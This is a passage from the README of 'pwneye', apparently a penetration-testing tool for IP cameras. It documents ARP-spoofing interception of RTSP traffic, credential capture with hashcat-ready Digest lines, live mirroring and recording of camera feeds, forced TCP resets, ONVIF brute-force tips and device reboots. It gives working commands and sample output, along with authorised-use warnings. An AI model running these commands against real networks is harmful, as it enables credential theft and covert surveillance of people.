viewer to obtain a fresh, complete handshake. Retries stop as soon as a new TCP connection/handshake from that viewer is observed, and fresh connection flows are protected from stale resets. In whole-network mode the reset is scoped to the camera/viewer pair from the detected mid-stream flow. In continuous mode `--force-reconnect` re-arms after each reset cycle with a short cooldown to avoid disrupting the fresh reconnect, so if another mid-stream session is detected later it can be reset again until CTRL-C.

#### Basic usage

With no mode flag, `--intercept` enables both credential capture and stream mirroring and runs until CTRL-C. `--only-creds` disables mirroring, `--only-mirror` disables credential capture, and both keep running until CTRL-C unless `--exit-on-success` is given.

```bash
# Default: whole local network, viewer *, credentials + mirroring until CTRL-C
sudo pwneye --intercept

# Whole local network, stop at the first credential or stream hit
sudo pwneye --intercept --exit-on-success

# Target a single camera and the whole subnet, then focus on the first viewer
sudo pwneye -t 192.168.1.135 --intercept

# Mirror only the live stream of one viewer/client talking to a camera
sudo pwneye -t 192.168.1.135 --viewer 192.168.1.50 --intercept --only-mirror

# Print new captured credentials only until CTRL-C
sudo pwneye -t 192.168.1.135 --viewer 192.168.1.50 --intercept --only-creds

# Choose one interface or all matching interfaces
sudo pwneye --intercept -i en0
sudo pwneye -t 192.168.1.135 --intercept -i all
```

Useful interception options:

- `--intercept`: enable ARP-based RTSP interception and skip ONVIF/RTSP probing; defaults to whole local network, `--viewer '*'`, credentials + mirroring, and running until CTRL-C
- `-t, --target TARGET`: camera IPv4 address (or resolvable hostname); omit it to target the whole local network
- `--viewer HOST|*`: viewer/client IPv4 address to MITM, or `*` for all live hosts on the subnet (default with `--intercept`: `*`)
- `-i, --interface IFACE|all`: interface for interception; by default the interface routing to TARGET, or the default outbound interface when no target is given
- `--only-creds`: print new captured Basic credentials or raw Digest hash material as they appear without mirroring; keeps running until CTRL-C unless `--exit-on-success`
- `--only-mirror`: mirror intercepted live RTSP flows without capturing/printing credentials; keeps running until CTRL-C unless `--exit-on-success`
- `--exit-on-success`: exit after the first hit in any mode (captured credentials or a discovered mirrored stream)
- `--force-reconnect`: when an already-active local session without SDP is observed, send TCP RST packets through the ARP MITM to make the viewer reconnect and expose a fresh handshake
- `--no-video`: report captured credentials or stream details without opening the viewer
- `--record`, `--snapshot`, `--legacy`, `--timeout`: reused with their usual meaning where applicable

`--only-creds` and `--only-mirror` cannot be used together. `--only-creds` cannot be combined with `--record` or `--snapshot`. `-u/--username` and `-p/--password` are rejected in interception mode because no credential bruteforce or cracking is performed there, and `--discover` cannot be combined with `--intercept`.

#### Capturing credentials only

`--only-creds` behaves like the credential capture step of a responder-style workflow: it prints new captured material as soon as an `Authorization` header is seen, without opening the viewer or attempting offline cracking, and keeps listening until CTRL-C (or stops at the first credential hit with `--exit-on-success`). Repeated captures of the same Basic credential or the same Digest nonce are suppressed so only new material is shown:

```bash
sudo pwneye -t 192.168.1.135 --viewer 192.168.1.50 --intercept --only-creds
```

Example output:

```text
[success] RTSP credentials captured

   Scheme: Digest
   Viewer: 192.168.1.50
   Camera: 192.168.1.135
   URL: rtsp://192.168.1.135:554/live
   Method: DESCRIBE
   Username: admin
   Realm: LIVE555 Streaming Media
   Nonce: ...
   URI: rtsp://192.168.1.135:554/live
   Response: ...
   Algorithm: MD5
   QOP: (none)
   NC: (none)
   CNonce: (none)
   Authorization: Digest username="admin", ...
   Hashcat: $sip$***admin*LIVE555 Streaming Media*DESCRIBE**rtsp://192.168.1.135:554/live**...*MD5*...
```

The captured Digest response is bound to the exact method and URI shown in the output; those values (and the nonce) must be preserved if the hash is processed externally. When the challenge uses a format supported by hashcat (`MD5` or `MD5-sess`), `pwneye` also prints a ready-to-use hashcat `-m 11400` (`$sip$`) line highlighted in yellow. The formatter is protocol-independent and can represent Digest captures from any supported protocol using the same fields. Basic credentials are shown in clear text.

#### Viewing the stream with mirroring

With the default `--intercept` mode, streams are mirrored automatically while captured credentials are still printed. Use `--only-mirror` when you want live mirroring without credential output:

```bash
# Default: whole local network, credentials + mirroring
sudo pwneye --intercept

# Mirror only, stop at the first stream hit
sudo pwneye -t 192.168.1.135 --intercept --only-mirror --exit-on-success
```

Example session output:

```text
[info] Scanning the local network for live hosts...
[info] Discovered 12 live host(s) on en0
[info] Enabling IPv4 forwarding...
[info] Starting ARP spoofing on en0...
[info] Observed RTSP traffic between 192.168.1.50 and 192.168.1.135
[warning] RTSP traffic detected from viewer 192.168.1.50; focusing ARP interception on that host
[success] Working RTSP stream discovered

   Camera: 192.168.1.135
   Viewer: 192.168.1.50
   Transport: RTP/AVP/TCP;unicast;interleaved=0-1;mode=PLAY
   Codec: H265/90000
   Source: intercepted RTSP session

[info] Opening live preview in the dedicated client...
```

The dedicated viewer receives the mirrored flow through a local SDP file. The `Snapshot` and `Record` controls in the focused view work normally because each action gets its own local UDP/SDP sink, so it does not collide with the live preview relay. `--record` and `--snapshot` can also be used from the CLI with the same interception session. By default closing the mirror viewer returns to interception and keeps listening until CTRL-C; add `--exit-on-success` to terminate after the first successful hit. A later new stream for the same camera (for example after a forced reconnect) can open the viewer again, while duplicate streams arriving concurrently from additional viewers of an already-mirrored camera are ignored.

#### Limitations and safety

- Interception only affects **IPv4 hosts on the same L2 broadcast domain** as the selected interface. It does not cross VLANs, routed subnets, VPNs, or Wi-Fi client isolation.
- Whole-network mode (no `-t`) poisons pairwise ARP entries between all discovered local hosts, so local IPv4 traffic between those hosts traverses the laptop while interception is active. Prefer `-t CAMERA` when the camera is known, and avoid whole-network mode on large or busy networks.
- Dynamic ARP Inspection, static ARP entries, port security and similar hardening can prevent or limit ARP poisoning. Wi-Fi access points may drop frames with spoofed source MACs, which can also make ARP restoration less reliable on wireless clients.
- Encrypted/cloud/P2P camera tunnels are not decrypted by interception; it only understands plain RTSP and RTP traffic.
- Stopping interception restores ARP entries and IPv4 forwarding, but some clients may need to reconnect their player if they held a poisoned ARP entry; always verify the cleanup messages before leaving a test network.
- Run interception only against networks and devices you own or are explicitly authorized to assess.

## Tips & Tricks

If `pwneye` were a video game, these are probably the tips you would see on the loading screen:

- **A strong web UI doesn't mean a secure camera:** A camera with a well-protected web interface is not necessarily well protected overall. It is common to find solid web lockout behavior while RTSP remains unauthenticated or accepts effectively unlimited attempts.
- **Use discovery when you can:** If `--discover` works on the local network, use it first. Vendor information, device metadata, and cached findings can make later RTSP work much quieter and more reliable.
- **ONVIF first can be the smarter move:** ONVIF and RTSP often share the same credentials. If ONVIF is exposed, it is usually smarter to bruteforce that side first with `--skip-rtsp` instead of hammering RTSP directly and making the stream unstable. When `pwneye` finds valid ONVIF credentials, it will try to reuse them on RTSP automatically.
- **Known vendors reduce noise:** If you already know the vendor, pass `--vendor` explicitly. It reduces requests and can help keep fragile targets stable.
- **Known paths beat blind guessing:** If you already know or suspect the path, use `--connection-string` instead of broad RTSP enumeration. It gives you tighter control over the request set and makes failures easier to interpret.
- **A recorder may expose more than one feed:** If a target looks like a DVR/NVR, try `--multi-channel` or a manual channel template before assuming it only exposes a single stream.
- **Reboot can be a recovery step:** If you have valid RTSP credentials but still cannot open the video, the stream may simply be unstable after repeated probing. If you also have ONVIF access, a blunt but often effective recovery step is `--reboot`.
- **A valid stream is not always a meaningful one:** Some devices will happily return a stream even for incorrect paths and incorrect channel IDs. Treat broad channel success as a hint until you confirm that the resulting feed is actually different.

## Acknowledgements

Special thanks to [@kaburagisec](https://github.com/kaburagisec) for [`onvif-python`](https://github.com/nirsimetri/onvif-python), the ONVIF library used by `pwneye`.
It made the ONVIF side of this project dramatically easier and more reliable.

Thanks to [Darix Deros](https://www.linkedin.com/in/knx/) for helping during testing and for sharing several useful suggestions that improved parts of the tool, including the ONVIF discovery workflow.

## Safety

Use `pwneye` only against assets you own or are explicitly authorized to assess.

This tool can enumerate services, test authentication, open streams, record video, interact with ONVIF administrative features, and, with sufficient privileges, reboot, reset, deface, or otherwise alter the behavior of a target device.

Even when your goal is only evidence collection, repeated RTSP probing can make fragile cameras unstable, and ONVIF actions can have immediate operational impact.

## License

This project is distributed under the GNU GPL3 License.
See `LICENSE.md`.
